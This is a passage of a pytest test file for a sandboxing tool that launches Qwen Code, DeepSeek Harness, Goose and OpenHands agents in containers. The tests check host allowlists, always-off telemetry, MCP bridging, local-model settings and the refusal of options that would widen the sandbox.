    qm.refused("--qwen-enable", "updates", "--mode", "high", match="widens the security mode high")


@qwen_scenario
def qwen_refuses_what_it_cannot_do_here(qm):
    """Rules for its own tools (so the mode paranoid), its own sandbox, --qwen-enable for another agent; a real start
    needs no opt-in."""
    assert qm.plan("--with", "claude")["companions"] == ["claude"]  # a layer of the team image since 0.1.98
    rules = qm.private_file("rules.json", json.dumps({"version": 1, "defaults": {"tool": "ask"}}))
    run = qm.run("--rules", str(rules))  # rules for its own tools: its hooks in its system settings
    assert qwen_settings(run)["hooks"]["PreToolUse"][0]["hooks"][0]["command"].endswith("--internal-hook qwen "
                                                                                        "PreToolUse")
    assert run.config["hooks"]["agent"] == "qwen" and run.config["hook_agent"] == "qwen"
    # while rules hold no extension loads: their hooks would run after the rule check (backlog A)
    command = run.config["command"]
    assert command[command.index("--extensions") + 1] == "none", command
    assert "--extensions" not in qm.run("--rules", str(rules), "--qwen-enable", "extension-hooks").config["command"]
    assert "--extensions" not in qm.run().config["command"], "no rules: extensions load"
    qm.refused("--rules", str(rules), agent_args=["--bare"], match="loads no hook at all")
    for args in (["--sandbox", "docker"], ["-s"], ["--sandbox=podman"], ["-ys"], ["--sandbox-image", "x"]):
        with pytest.raises(ValueError, match="own sandbox"):
            qm.run(agent_args=args)
    qm.run(agent_args=["--model", "qwen3-coder-plus"])  # an argument of its own is fine
    assert "experimental" not in qm.plan()["qwen"]
    assert "live-tested" not in qm.run().err


@qwen_scenario
def qwen_telemetry_is_never_switchable(qm):
    """The user's rule: Qwen Code's telemetry is always off. With every feature on and --telemetry on the plan opens no
    telemetry host; the pins, variables and the proxy's refusal hold; what would open, hide or turn it on is refused
    (the agent's own --telemetry options too: they win over settings and variables)."""
    every = ",".join(QWEN_MODULE.FEATURES)
    plan = qm.plan("--qwen-enable", every, "--telemetry", "on")
    for host in plan["https_hosts"]:
        assert not any(QWEN_MODULE.host_matches_any(host, telemetry) for telemetry in QWEN_MODULE.TELEMETRY_HOSTS)
    assert plan["qwen"]["telemetry"]["switchable"] is False
    assert plan["qwen"]["telemetry"]["blocked_hosts"] == list(QWEN_MODULE.TELEMETRY_HOSTS)
    run = qm.run("--qwen-enable", every, "--telemetry", "on")
    settings = qwen_settings(run)
    assert settings["privacy"] == {"usageStatisticsEnabled": False}
    assert settings["telemetry"] == {"enabled": False, "logPrompts": False, "includeSensitiveSpanAttributes": False}
    for key, value in QWEN_MODULE.TELEMETRY_ENV.items():
        assert run.env[key] == value
    refused = [rule for source in run.proxy["rules"] if source["name"] == "telemetry" for rule in source["http"]
               if rule["decision"] == "deny" and rule["id"].startswith("telemetry-qwen-")]
    assert sorted(host for rule in refused for host in (rule["host"] if isinstance(rule["host"], list)
                                                        else [rule["host"]])) == sorted(QWEN_MODULE.rule_hosts())
    qm.refused("--allow-host", "gb4w8c3ygj-default-sea.rum.aliyuncs.com", match="telemetry is always off")
    qm.refused("--allow-host", "*.aliyuncs.com", match="telemetry is always off")
    qm.refused("--allow-host", "play.googleapis.com", match="telemetry is always off")
    qm.refused("--no-inspect", "*.rum.aliyuncs.com", match="telemetry")
    qm.refused("--egress-all-allow", "--no-proxy", match="telemetry is always off")
    for args in (["--telemetry"], ["--telemetry-target", "gcp"], ["--telemetry-otlp-endpoint=http://x"]):
        with pytest.raises(ValueError, match="telemetry is always off"):
            qm.run(agent_args=args)


@qwen_scenario
def qwen_gets_the_mcp_servers_through_the_bridge(qm):
    run = qm.run("--mcp", "demo")
    command = run.config["command"]
    config = json.loads(command[command.index("--mcp-config") + 1])
    # alwaysLoadTools: declared to the model, not deferred behind Qwen Code's tool_search (qwen.mcp_args).
    assert config == {"mcpServers": {"demo": {"command": "python3", "args": s.mcp_bridge_args("demo"),
                                              "alwaysLoadTools": True,
                                              "timeout": s.DEFAULT_MCP_TOOL_TIMEOUT * 1000}}}


@qwen_scenario
def qwen_model_effort_and_skip_permissions(qm):
    run = qm.run("--model", "qwen3-coder-plus", "--effort", "high", "--dangerously-skip-permissions")
    command = run.config["command"]
    assert "--yolo" in command and command[command.index("--model") + 1] == "qwen3-coder-plus"
    assert "--effort" not in command and qwen_settings(run)["model"] == {
        "reasoningEffort": "high", "maxSessionTurns": QWEN_MODULE.MAX_SESSION_TURNS}
    # -D: YOLO in the system settings too, folder trust off (Qwen Code turns --yolo alone into default in a folder
    # it does not trust); without -D neither.
    assert qwen_settings(run)["tools"] == {"sandbox": False, "approvalMode": "yolo"}
    assert qwen_settings(run)["security"] == {"folderTrust": {"enabled": False}}
    plain = qwen_settings(qm.run("--model", "qwen3-coder-plus"))
    assert plain["tools"] == {"sandbox": False} and "security" not in plain
    qm.refused("--effort", "minimal", match="--effort for qwen is one of")


@qwen_scenario
def qwen_with_a_local_model(qm):
    """--llm: OpenAI-compatible auth in the system settings with the server's /v1 URL and the model, the placeholder
    as key, the loop guard's turn limit and Qwen Code's own loop protection, its instructions appended to the
    system prompt; nothing in the HOME."""
    if qm.backend == "bwrap":
        llm_endpoint(qm, url="http://10.0.0.5:11434")
    else:
        llm_endpoint(qm, url="http://127.0.0.1:11434")
    plan = qm.plan("--llm", "gpu")
    assert plan["llm"]["config"] == "/etc/qwen-code/settings.json" and plan["llm"]["api"] == "openai-chat"
    run = qm.run("--llm", "gpu")
    settings = qwen_settings(run)
    url = plan["llm"]["agent_url"]
    assert settings["security"] == {"auth": {"selectedType": "openai"}} and settings["model"]["name"] == "qwen3:8b"
    entry = settings["modelProviders"]["openai"][0]
    assert entry["id"] == "qwen3:8b" and entry["baseUrl"] == url and entry["envKey"] == "OPENAI_API_KEY"
    assert settings["model"]["skipLoopDetection"] is True, "Qwen Code's heuristics halt a local model's reasoning"
    assert settings["tools"] == {"sandbox": False, "exclude": ["read_mcp_resource"]}, "a local model's MCP trap"
    assert settings["model"]["maxSessionTurns"] == QWEN_MODULE.MAX_SESSION_TURNS, "the guard's steps only when set"
    # A slow local model: an hour idle and per request in the entry (it wins over model.generationConfig), the same in
    # the variables (llm.agent_wait); no memory extraction after every turn.
    assert {"timeout": 3_600_000, "streamIdleTimeoutMs": 3_600_000, "maxRetries": 2}.items() <= \
        entry["generationConfig"].items()
    assert run.env["QWEN_STREAM_MAX_LIFETIME_MS"] == "3600000" and run.env["QWEN_STREAM_IDLE_TIMEOUT_MS"] == "3600000"
    assert run.env["QWEN_CODE_API_TIMEOUT_MS"] == "3600000"
    assert settings["memory"] == {"enableManagedAutoMemory": False, "enableManagedAutoDream": False}
    assert run.env["OPENAI_API_KEY"] == PLACEHOLDER and run.env["OPENAI_BASE_URL"] == url
    command = run.config["command"]
    assert command[command.index("--append-system-prompt") + 1] == s.load_llm_module().LOOP_TEXT
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed)
    off = qm.run("--llm", "gpu", "--llm-param", "loop_guard=off")
    assert "--append-system-prompt" not in off.config["command"]
    assert qwen_settings(off)["model"]["maxSessionTurns"] == QWEN_MODULE.MAX_SESSION_TURNS
    steps = qm.run("--llm", "gpu", "--llm-param", "loop_guard.steps=200")
    assert qwen_settings(steps)["model"]["maxSessionTurns"] == 200


@qwen_scenario
def qwen_presets_start(qm):
    """Coding with Qwen Code (its provider, PyPI, npm, GitHub) and Qwen Code with a local model (only the server, the
    loop guard on): a dry run and a whole start each."""
    endpoint = {"kind": "lmstudio", "url": "http://127.0.0.1:1234", "model": "qwen/qwen3-coder-30b"}
    store = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "llm.json"
    store.parent.mkdir(parents=True, exist_ok=True)
    store.write_text(json.dumps({"version": 1, "endpoints": {"ollama": endpoint}}))
    plan = qm.plan("--preset", "coding-qwen")
    assert plan["https_hosts"][:len(s.PROVIDERS["qwen"])] == s.PROVIDERS["qwen"] and "pypi.org" in plan["https_hosts"]
    assert qwen_settings(qm.run("--preset", "coding-qwen"))["privacy"] == {"usageStatisticsEnabled": False}
    if qm.backend == "bwrap":
        return  # the host's loopback: Podman only (the start says so)
    plan = qm.plan("--preset", "qwen-local-llm")
    assert plan["https_hosts"] == [] and plan["llm"]["config"] == "/etc/qwen-code/settings.json"
    settings = qwen_settings(qm.run("--preset", "qwen-local-llm"))
    assert settings["modelProviders"]["openai"][0]["baseUrl"] == "http://127.0.0.1:1234/v1"
    assert settings["model"]["name"] == "qwen/qwen3-coder-30b" and settings["model"]["loopProtection"] == "stop"


@qwen_scenario
def qwen_at_openrouter(qm):
    """--llm at OpenRouter: the same OpenAI-compatible auth at https://openrouter.ai/api/v1; only OpenRouter's /api is
    open, the key on the wire only."""
    llm_endpoint(qm, name="openrouter", kind="openai-compatible", url="https://openrouter.ai/api/v1",
                 model="qwen/qwen3-coder")
    plan = qm.plan("--llm", "openrouter", "--no-provider-defaults")
    assert plan["https_hosts"] == ["openrouter.ai"] and plan["llm"]["agent_url"] == "https://openrouter.ai/api/v1"
    assert plan["llm"]["placeholder"] == PLACEHOLDER and plan["llm"]["http_rule"] == "openrouter.ai * /api/**"
    run = qm.run("--llm", "openrouter", "--no-provider-defaults")
    assert qwen_settings(run)["modelProviders"]["openai"][0]["baseUrl"] == "https://openrouter.ai/api/v1"
    assert run.proxy["llm"][0]["placeholder"] == PLACEHOLDER and run.proxy["llm"][0]["key"] == LLM_KEY
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed)


# --- DeepSeek Harness (experimental): its patch, its command line, telemetry, local models ----------------------

DSH, dsh_scenario = scenarios()
DSH_MODULE = s.load_dsh_module()


def dsh_patch(run):
    return json.loads(run.managed["dsh"]["sandbox-ai.patch.yml"])


@dsh_scenario
def dsh_starts_its_chat_with_the_patch(dm):
    """A plain start: DeepSeek's API and platform open, sandbox-ai's chat in the terminal (/etc/dsh/chat.py), which
    runs DSH's headless profile for each message with the chat's patch and sandbox-ai's own last, both read-only at
    /etc/dsh with the telemetry rows disabled; the start says what the chat is. -- web: the web UI on the sandbox's
    loopback through its window's script (/etc/dsh/web.py), which says how to reach it (--browser)."""
    plan = dm.plan()
    assert plan["https_hosts"] == s.PROVIDERS["dsh"] and plan["image"] == "localhost/dsh-sandbox:latest"
    assert "experimental" not in plan["dsh"] and plan["dsh"]["profile"] == "chat" and plan["dsh"]["web_ui"] is None
    assert plan["dsh"]["terminal_ui"] is True and plan["dsh"]["note"] == DSH_MODULE.CHAT_NOTE
    run = dm.run()
    command = run.config["command"]
    assert command[:6] == ["python3", "-I", DSH_MODULE.CHAT_SCRIPT, "--notice", DSH_MODULE.CHAT_NOTE, "--"]
    assert command[6].endswith("dsh") and command[7:] == ["headless", "--patch", DSH_MODULE.CHAT_PATCH, "--patch",
                                                         DSH_MODULE.PATCH]
    assert run.managed["dsh"]["chat.py"] == (Path(s.__file__).parent / "dsh_chat.py").read_text()
    assert json.loads(run.managed["dsh"]["sandbox-ai-chat.patch.yml"]) == DSH_MODULE.CHAT_ROWS
    assert f"note: {DSH_MODULE.CHAT_NOTE}" in run.err
    web = dm.run(agent_args=["web"])
    command = web.config["command"]
    assert command[:6] == ["python3", "-I", DSH_MODULE.WEB_SCRIPT, "--notice", DSH_MODULE.WEB_ONLY, "--"]
    assert command[6].endswith("dsh") and command[7:] == ["web", "--patch", DSH_MODULE.PATCH, "--no-open", "--host",
                                                         "127.0.0.1", "--port", "3080"]
    assert web.managed["dsh"]["web.py"] == (Path(s.__file__).parent / "dsh_web.py").read_text()
    assert f"note: {DSH_MODULE.WEB_ONLY}" in web.err
    assert dm.plan(agent_args=["web"])["dsh"]["web_ui"] == DSH_MODULE.WEB_URL
    if dm.backend == "podman":  # the host's port 3080 relayed into the sandbox: the web UI moves aside
        moved = dm.run("--allow-host-port", "3080", agent_args=["web"])
        assert moved.config["command"][-2:] == ["--port", "3081"] and "3080" in moved.firewall
        assert dm.plan("--allow-host-port", "3080", agent_args=["web"])["dsh"]["web_ui"] == "http://127.0.0.1:3081/"
    assert dsh_patch(run) == DSH_MODULE.TELEMETRY_PINNED
    assert run.env["DSH_TELEMETRY_DISABLED"] == "1" and run.env["DSH_HOME"] == "/root/.dsh"
    assert "DSH_PERMISSION_MODE" not in run.env
    assert ("dst=/etc/dsh,ro" if dm.backend == "podman" else "/dsh /etc/dsh") in run.joined
    assert "live-tested" not in run.err
    headless = dm.run(agent_args=["headless", "run the tests"]).config["command"]
    assert headless[1:] == ["headless", "--patch", DSH_MODULE.PATCH, "run the tests"]
    profile = dm.run(agent_args=["--profile", "acp"]).config["command"]
    assert profile[1:] == ["--profile", "acp", "--patch", DSH_MODULE.PATCH]


@dsh_scenario
def dsh_refuses_what_it_cannot_do_here(dm):
    assert dm.plan("--with", "claude")["companions"] == ["claude"]  # a layer of the team image since 0.1.98
    rules = dm.private_file("rules.json", json.dumps({"version": 1, "defaults": {"tool": "ask"}}))
    run = dm.run("--rules", str(rules))  # rules for its own tools: sandbox-ai's plugin, inserted by the patch
    assert {"id": "sandbox-ai-hooks", "name": DSH_MODULE.HOOKS_PLUGIN, "config": {}} in [
        entry for row in dsh_patch(run) for entry in row.get("insert", [])]
    assert run.managed["dsh"]["sandbox-ai-hooks.mjs"] == DSH_MODULE.HOOKS_SCRIPT
    for args, why in ((["desktop"], "not in a sandbox"), (["plugin", "--profile", "web", "add", "x"], "not in a sandbox"),
                      (["web", "--patch", "mine.yml"], "--patch in DSH's arguments")):
        with pytest.raises(ValueError, match=why):
            dm.run(agent_args=args)
    dm.refused("--effort", "high", match="reasoningEfforts")
    dm.refused("--qwen-enable", "updates", match="is for Qwen Code")
    assert "experimental" not in dm.plan()["dsh"]
    assert "live-tested" not in dm.run().err


@dsh_scenario
def dsh_telemetry_is_never_switchable(dm):
    plan = dm.plan("--telemetry", "on")
    assert not any(DSH_MODULE.host_matches_any(host, telemetry) for host in plan["https_hosts"]
                   for telemetry in DSH_MODULE.TELEMETRY_HOSTS)
    assert plan["dsh"]["telemetry"]["switchable"] is False
    run = dm.run("--telemetry", "on")
    assert dsh_patch(run)[-2:] == DSH_MODULE.TELEMETRY_PINNED
    for key, value in DSH_MODULE.TELEMETRY_ENV.items():
        assert run.env[key] == value
    refused = [rule for source in run.proxy["rules"] if source["name"] == "telemetry" for rule in source["http"]
               if rule["decision"] == "deny" and rule["id"].startswith("telemetry-dsh-")]
    assert [host for rule in refused for host in (rule["host"] if isinstance(rule["host"], list)
                                                  else [rule["host"]])] == list(DSH_MODULE.TELEMETRY_HOSTS)
    dm.refused("--allow-host", "dsh-otel-collector.deepseeksvc.com", match="telemetry is always off")
    dm.refused("--allow-host", "*.deepseeksvc.com", match="telemetry is always off")
    dm.refused("--no-inspect", "dsh-otel-collector.deepseeksvc.com", match="telemetry")
    dm.refused("--egress-all-allow", "--no-proxy", match="telemetry is always off")


@dsh_scenario
def dsh_mcp_model_and_skip_permissions(dm):
    run = dm.run("--mcp", "demo", "--model", "deepseek-pro", "--dangerously-skip-permissions")
    rows = dsh_patch(run)
    assert rows[0] == {"id": "agent-default-model", "config": {"provider": "deepseek-official", "model": "deepseek-pro"}}
    server = rows[1]["insert"][0]
    assert server["name"] == "@deepseek-ai/dsh-mcp-client" and server["config"]["serverName"] == "demo"
    assert server["config"]["command"] == "python3" and server["config"]["args"] == s.mcp_bridge_args("demo")
    assert run.env["DSH_PERMISSION_MODE"] == "danger-full-access" and "--model" not in run.config["command"]


@dsh_scenario
def dsh_presets_start(dm):
    endpoint = {"kind": "ollama", "url": "http://127.0.0.1:11434", "model": "qwen3-coder"}
    store = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "llm.json"
    store.parent.mkdir(parents=True, exist_ok=True)
    store.write_text(json.dumps({"version": 1, "endpoints": {"ollama": endpoint}}))
    plan = dm.plan("--preset", "coding-dsh")
    assert set(s.PROVIDERS["dsh"]) <= set(plan["https_hosts"]) and "registry.npmjs.org" in plan["https_hosts"]
    if dm.backend == "bwrap":
        return
    plan = dm.plan("--preset", "dsh-local-llm")
    assert plan["https_hosts"] == [] and plan["llm"]["config"] == "/etc/dsh/sandbox-ai.patch.yml"
    rows = {row.get("id"): row for row in dsh_patch(dm.run("--preset", "dsh-local-llm"))}
    assert rows["agent-default-model"]["config"] == {"provider": "sandbox-ai", "model": "qwen3-coder"}


@dsh_scenario
def dsh_with_a_local_model(dm):
    """--llm: a chat-completions route of its own as the default model, the key from SANDBOX_AI_LLM_KEY (the
    placeholder), the loop guard's instructions in the system prompt; nothing in the HOME."""
    llm_endpoint(dm, url="http://10.0.0.5:11434")
    plan = dm.plan("--llm", "gpu")
    assert plan["llm"]["config"] == "/etc/dsh/sandbox-ai.patch.yml"
    run = dm.run("--llm", "gpu")
    rows = {row.get("id"): row for row in dsh_patch(run)}
    route = rows["llm-pi-ai"]["config"]["providers"]["sandbox-ai"]
    assert route["api"] == "openai-completions" and route["baseURL"] == plan["llm"]["agent_url"]
    assert route["apiKeyEnv"] == "SANDBOX_AI_LLM_KEY" and route["models"][0]["id"] == "qwen3:8b"
    assert rows["agent-default-model"]["config"] == {"provider": "sandbox-ai", "model": "qwen3:8b"}
    assert s.load_llm_module().LOOP_TEXT in rows["system-prompt"]["config"]["personaPrefix"]
    assert run.env["SANDBOX_AI_LLM_KEY"] == PLACEHOLDER and LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed)


# --- Goose (experimental): its variables, its system configuration, its features, telemetry, local models ----------

GOOSE, goose_scenario = scenarios()
GOOSE_MODULE = s.load_goose_module()


def goose_config(run):
    return json.loads(run.managed["goose"]["config.yaml"])


def goose_denied(run, prefix=""):
    """The hosts the proxy's ruleset telemetry refuses in this run (its rules' ids starting with PREFIX)."""
    return [host for source in run.proxy["rules"] if source["name"] == "telemetry" for rule in source["http"]
            if rule["decision"] == "deny" and rule["id"].startswith(prefix)
            for host in (rule["host"] if isinstance(rule["host"], list) else [rule["host"]])]


@goose_scenario
def goose_starts_with_its_system_configuration(gm):
    """A plain start: no provider host of its own (Goose has no maker's model), the system configuration read-only
    at /etc/goose with the sandbox's mode and no keyring, the telemetry variables set, Goose itself as the command
    (no background part), the model catalog's download refused quietly by the proxy."""
    plan = gm.plan()
    assert plan["https_hosts"] == [] and plan["image"] == "localhost/goose-sandbox:latest"
    assert "experimental" not in plan["goose"] and plan["goose"]["enabled"] == [] and plan["goose"]["background"] == []
    assert set(plan["goose"]["off"]) == set(GOOSE_MODULE.FEATURES) and plan["goose"]["version"] == GOOSE_MODULE.VERSION
    run = gm.run()
    config = goose_config(run)
    assert config["GOOSE_MODE"] == "smart_approve" and config["GOOSE_TELEMETRY_ENABLED"] is False
    assert "extensions" not in config and "GOOSE_PROVIDER" not in config
    assert run.env["GOOSE_TELEMETRY_OFF"] == "1" and run.env["GOOSE_DISABLE_KEYRING"] == "1"
    assert "GOOSE_MODE" not in run.env, "the sandbox's mode is the configuration's; -D sets auto"
    assert ("dst=/etc/goose,ro" if gm.backend == "podman" else "/goose /etc/goose") in run.joined
    command = run.config["command"]
    assert command[0].endswith("goose") and command[1:] == []
    assert "models.dev" in goose_denied(run), "its model catalog's download: refused quietly"
    assert "live-tested" not in run.err


@goose_scenario
def goose_features_open_only_their_hosts(gm):
    """--goose-enable: each feature's hosts pinned like --allow-host, the Telegram gateway's bot token from its
    secret, the background parts started before Goose (goose serve on the loopback, the gateway), the rest off."""
    plan = gm.plan("--goose-enable", "local-inference,model-catalog")
    assert plan["https_hosts"] == [*GOOSE_MODULE.FEATURES["local-inference"]["hosts"], "models.dev"]
    assert [entry["feature"] for entry in plan["goose"]["enabled"]] == ["local-inference", "model-catalog"]
    assert "api.telegram.org" not in plan["https_hosts"] and "github.com" not in plan["https_hosts"]
    run = gm.run("--goose-enable", "model-catalog")
    assert "models.dev" not in goose_denied(run), "opened: no longer refused"
    gm.refused("--goose-enable", "docker", match="not a Goose feature")
    gm.refused("--goose-enable", "updates", "--offline", match="needs the network")
    gm.refused("--goose-enable", "updates", "--mode", "high", match="widens the security mode high")


@goose_scenario
def goose_runs_its_scheduler_and_gateway_in_the_background(gm):
    s.load_secret_store_module().main(["set", "goose_telegram", "--from-env", "GOOSE_FAKE_BOT"], out=lambda line: None)
    plan = gm.plan("--goose-enable", "scheduler,gateway:telegram")
    assert plan["https_hosts"] == ["api.telegram.org"] and plan["goose"]["background"] == ["gateway", "serve"]
    run = gm.run("--goose-enable", "scheduler", "--goose-enable", "gateway:telegram", agent_args=["session"])
    command = run.config["command"]
    assert command[:2] == ["/bin/sh", "-c"] and command[3].endswith("goose") and command[4:] == ["session"]
    script = command[2]
    assert 'serve --host 127.0.0.1 --port 3284' in script and 'gateway start --bot-token "$TELEGRAM_BOT_TOKEN"' in script
    assert script.rstrip().endswith('exec "$0" "$@"') and "GOOSE_SERVER__SECRET_KEY=" in script
    assert run.env["TELEGRAM_BOT_TOKEN"] == os.environ["GOOSE_FAKE_BOT"], "the secret, as --secret-env gives it"


@goose_scenario
def goose_refuses_what_it_cannot_do_here(gm):
    """Rules for its own tools (the mode paranoid), --goose-enable for another agent, a subcommand of a feature that
    is off, goose serve on another address; a real start needs no opt-in."""
    rules = gm.private_file("rules.json", json.dumps({"version": 1, "defaults": {"tool": "ask"}}))
    run = gm.run("--rules", str(rules))  # rules for its own tools: sandbox-ai's plugin in /etc/goose
    hooks = json.loads(run.managed["goose"]["sandbox-ai-hooks/hooks/hooks.json"])["hooks"]
    assert hooks["PreToolUse"][0]["hooks"][0]["command"].endswith("--internal-hook goose PreToolUse")
    assert run.config["hooks"]["agent"] == "goose"
    for args, why in ((["update"], "needs --goose-enable updates"), (["local-models", "search", "x"], "local-inference"),
                      (["gateway", "start", "telegram"], "gateway:telegram"),
                      (["serve", "--host", "0.0.0.0"], "loopback only"),
                      (["serve", "--dangerously-unauthenticated"], "keeps its key")):
        with pytest.raises(ValueError, match=why):
            gm.run(agent_args=args)
    gm.run(agent_args=["run", "--text", "update the readme"])  # a word of the task is no subcommand
    gm.run("--goose-enable", "updates", agent_args=["update"])
    assert "experimental" not in gm.plan()["goose"]
    assert "live-tested" not in gm.run().err


@goose_scenario
def goose_telemetry_is_never_switchable(gm):
    """The user's rule: Goose's telemetry is always off. With every feature on and --telemetry on the plan opens no
    telemetry host; the variables and the proxy's refusal hold; what would open or hide them is refused."""
    s.load_secret_store_module().main(["set", "goose_telegram", "--from-env", "GOOSE_FAKE_BOT"], out=lambda line: None)
    every = ",".join(GOOSE_MODULE.FEATURES)
    plan = gm.plan("--goose-enable", every, "--telemetry", "on")
    for host in plan["https_hosts"]:
        assert not any(GOOSE_MODULE.host_matches_any(host, telemetry) for telemetry in GOOSE_MODULE.TELEMETRY_HOSTS)
    assert plan["goose"]["telemetry"]["switchable"] is False
    assert plan["goose"]["telemetry"]["blocked_hosts"] == list(GOOSE_MODULE.TELEMETRY_HOSTS)
    run = gm.run("--goose-enable", every, "--telemetry", "on")
    for key, value in GOOSE_MODULE.TELEMETRY_ENV.items():
        assert run.env[key] == value
    assert goose_config(run)["GOOSE_TELEMETRY_ENABLED"] is False
    assert sorted(goose_denied(run, "telemetry-goose-")) == sorted(GOOSE_MODULE.rule_hosts())
    gm.refused("--allow-host", "us.i.posthog.com", match="telemetry is always off")
    gm.refused("--allow-host", "*.posthog.com", match="telemetry is always off")
    gm.refused("--no-inspect", "us.i.posthog.com", match="telemetry")
    gm.refused("--egress-all-allow", "--no-proxy", match="telemetry is always off")


@goose_scenario
def goose_gets_the_mcp_servers_as_extensions(gm):
    run = gm.run("--mcp", "demo")
    extension = goose_config(run)["extensions"]["demo"]
    assert extension["type"] == "stdio" and extension["cmd"] == "python3"
    assert extension["args"] == s.mcp_bridge_args("demo") and extension["enabled"] is True
    assert "--mcp-config" not in run.config["command"]


@goose_scenario
def goose_model_effort_skip_permissions_and_api_keys(gm):
    """--model and --effort as Goose's variables (no option of its own at the top), -D its mode auto, an Anthropic
    key's start with the provider anthropic in the system configuration."""
    run = gm.run("--model", "claude-sonnet-4-5", "--effort", "high", "--dangerously-skip-permissions")
    assert run.env["GOOSE_MODEL"] == "claude-sonnet-4-5" and run.env["GOOSE_THINKING_EFFORT"] == "high"
    assert run.env["GOOSE_MODE"] == "auto" and "--model" not in run.config["command"]
    gm.refused("--effort", "xhigh", match="--effort for goose is one of")
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "GOOSE_FAKE_BOT"],
                                      out=lambda line: None)
    run = gm.run("--api-key", "api.anthropic.com=ANTHROPIC_API_KEY")
    assert goose_config(run)["GOOSE_PROVIDER"] == "anthropic"
    assert run.env["ANTHROPIC_API_KEY"] != os.environ["GOOSE_FAKE_BOT"], "a placeholder, the key on the wire only"


@goose_scenario
def goose_with_a_local_model(gm):
    """--llm: Goose's OpenAI provider at the server's /v1 URL with the model, the placeholder as key, the loop
    guard's turn limit and its instructions in every turn (a read-only file in /etc/goose); nothing in the HOME."""
    if gm.backend == "bwrap":
        llm_endpoint(gm, url="http://10.0.0.5:11434")
    else:
        llm_endpoint(gm, url="http://127.0.0.1:11434")
    plan = gm.plan("--llm", "gpu")
    assert plan["llm"]["config"].startswith("environment") and plan["llm"]["api"] == "openai-chat"
    run = gm.run("--llm", "gpu")
    url = plan["llm"]["agent_url"]
    assert run.env["GOOSE_PROVIDER"] == "openai" and run.env["GOOSE_MODEL"] == "qwen3:8b"
    assert run.env["OPENAI_BASE_URL"] == url and run.env["OPENAI_API_KEY"] == PLACEHOLDER
    assert int(run.env["GOOSE_MAX_TURNS"]) > 0 and run.env["GOOSE_MOIM_MESSAGE_FILE"] == GOOSE_MODULE.LOOP_FILE
    assert run.managed["goose"]["sandbox-ai-loop-guard.md"] == s.load_llm_module().LOOP_TEXT
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed)
    off = gm.run("--llm", "gpu", "--llm-param", "loop_guard=off")
    assert "GOOSE_MAX_TURNS" not in off.env and "GOOSE_MOIM_MESSAGE_FILE" not in off.env
    assert "sandbox-ai-loop-guard.md" not in off.managed["goose"]


@goose_scenario
def goose_presets_start(gm):
    """Coding with Goose (Anthropic's API by its key, PyPI, npm, GitHub) and Goose with a local model (only the
    server, the loop guard on): a dry run and a whole start each."""
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "GOOSE_FAKE_BOT"],
                                      out=lambda line: None)
    plan = gm.plan("--preset", "coding-goose")
    assert "api.anthropic.com" in plan["https_hosts"] and "pypi.org" in plan["https_hosts"]
    assert goose_config(gm.run("--preset", "coding-goose"))["GOOSE_PROVIDER"] == "anthropic"
    if gm.backend == "bwrap":
        return  # the host's loopback: Podman only (the start says so)
    endpoint = {"kind": "lmstudio", "url": "http://127.0.0.1:1234", "model": "qwen/qwen3-coder-30b"}
    store = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "llm.json"
    store.parent.mkdir(parents=True, exist_ok=True)
    store.write_text(json.dumps({"version": 1, "endpoints": {"ollama": endpoint}}))
    plan = gm.plan("--preset", "goose-local-llm")
    assert plan["https_hosts"] == [] and plan["llm"]["config"].startswith("environment")
    run = gm.run("--preset", "goose-local-llm")
    assert run.env["OPENAI_BASE_URL"] == "http://127.0.0.1:1234/v1" and run.env["GOOSE_MODEL"] == "qwen/qwen3-coder-30b"


@goose_scenario
def goose_at_openrouter(gm):
    """--llm at OpenRouter: Goose's OpenAI provider at https://openrouter.ai/api/v1; only OpenRouter's /api is open,
    the key on the wire only."""
    llm_endpoint(gm, name="openrouter", kind="openai-compatible", url="https://openrouter.ai/api/v1",
                 model="anthropic/claude-sonnet-5.5")
    plan = gm.plan("--llm", "openrouter", "--no-provider-defaults")
    assert plan["https_hosts"] == ["openrouter.ai"] and plan["llm"]["agent_url"] == "https://openrouter.ai/api/v1"
    run = gm.run("--llm", "openrouter", "--no-provider-defaults")
    assert run.env["OPENAI_BASE_URL"] == "https://openrouter.ai/api/v1" and run.env["GOOSE_PROVIDER"] == "openai"
    assert run.proxy["llm"][0]["placeholder"] == PLACEHOLDER and run.proxy["llm"][0]["key"] == LLM_KEY
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed)


# --- OpenHands (experimental): its settings, its variables, its features, telemetry, local models ------------------

OPENHANDS, openhands_scenario = scenarios()
OPENHANDS_MODULE = s.load_openhands_module()


def openhands_settings(run):
    return json.loads(run.managed["openhands"]["settings.json"])


@openhands_scenario
def openhands_starts_its_canvas_with_its_settings(om):
    """A plain start: no provider host of its own, the settings its start applies read-only at /etc/openhands (the
    approvals on, the consent denied), the variables that pin the reviewed release, the local runtime and its
    telemetry, and the Canvas on the sandbox's loopback as the command."""
    plan = om.plan()
    assert plan["https_hosts"] == [] and plan["image"] == "localhost/openhands-sandbox:latest"
    assert "experimental" not in plan["openhands"] and plan["openhands"]["enabled"] == []
    assert set(plan["openhands"]["off"]) == set(OPENHANDS_MODULE.FEATURES)
    assert plan["openhands"]["web_ui"] == "http://127.0.0.1:8000/" and plan["openhands"]["runtime"] == "local"
    run = om.run()
    settings = openhands_settings(run)
    assert settings["conversation_settings_diff"] == {"confirmation_mode": True, "security_analyzer": "llm"}
    assert settings["misc_settings_diff"]["telemetry"] == {"consent": "denied", "managed": True}
    assert settings["agent_settings_diff"] == {}
    assert run.env["OH_CONVERSATION_RUNTIME"] == "local" and run.env["DO_NOT_TRACK"] == "1"
    assert run.env["OH_AGENT_SERVER_VERSION"] == OPENHANDS_MODULE.SERVER_VERSION
    assert "SANDBOX_AI_OPENHANDS_AUTOMATIONS" not in run.env
    assert ("dst=/etc/openhands,ro" if om.backend == "podman" else "/openhands /etc/openhands") in run.joined
    command = run.config["command"]
    assert command[0].endswith("openhands") and command[1:] == ["--host", "127.0.0.1", "--port", "8000"]
    assert "live-tested" not in run.err
    task = om.run(agent_args=["task", "--text=fix the tests"])
    assert task.config["command"][1:] == ["task", "--text=fix the tests"]


@openhands_scenario
